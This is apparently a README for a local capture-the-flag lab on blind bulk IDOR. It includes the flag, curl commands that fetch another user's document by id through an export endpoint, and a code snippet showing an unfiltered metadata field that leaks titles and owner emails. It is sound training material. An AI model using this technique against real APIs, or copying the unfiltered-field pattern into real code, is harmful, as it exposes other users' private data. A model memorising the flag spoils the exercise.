# Blind / Bulk IDOR — Medium

**Category:** 05-idor
**Flag:** `FLAG{blind_bulk_idor_medium_ok}`

## Objective

Content is filtered by ownership now. A second field in the same
response isn't.

## Run

```bash
./run.sh   # port 13602
```

## Curl

```bash
REG=$(curl -s -X POST http://localhost:13602/register -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}')
TOKEN=$(curl -s -X POST http://localhost:13602/login -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}' | python3 -c "import sys,json;print(json.load(sys.stdin)['token'])")
MYID=$(echo "$REG" | python3 -c "import sys,json;print(json.load(sys.stdin)['id'])")

curl -s -X POST http://localhost:13602/api/documents/export \
  -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
  -d "{\"ids\":[$MYID,1]}"
```

## The Bug

```js
const owned = ids.map(...).filter((d) => d && d.ownerId === req.userId);        // ✅ filtered
const metadata = ids.map((id) => ({ id, title: d.title, ownerEmail: d.ownerEmail }));  // 🚨 not filtered
res.json({ documents: owned, metadata });
```

`documents` only contains what you own — but `metadata`, added later
for an export audit trail, includes the title and owner email for
EVERY id you asked about. No file content leaks, but the flag was
hiding in the title field, and the owner's email leaks too. Partial,
"blind" IDOR is still IDOR — auxiliary fields in a response are easy to
forget when hardening the main one.
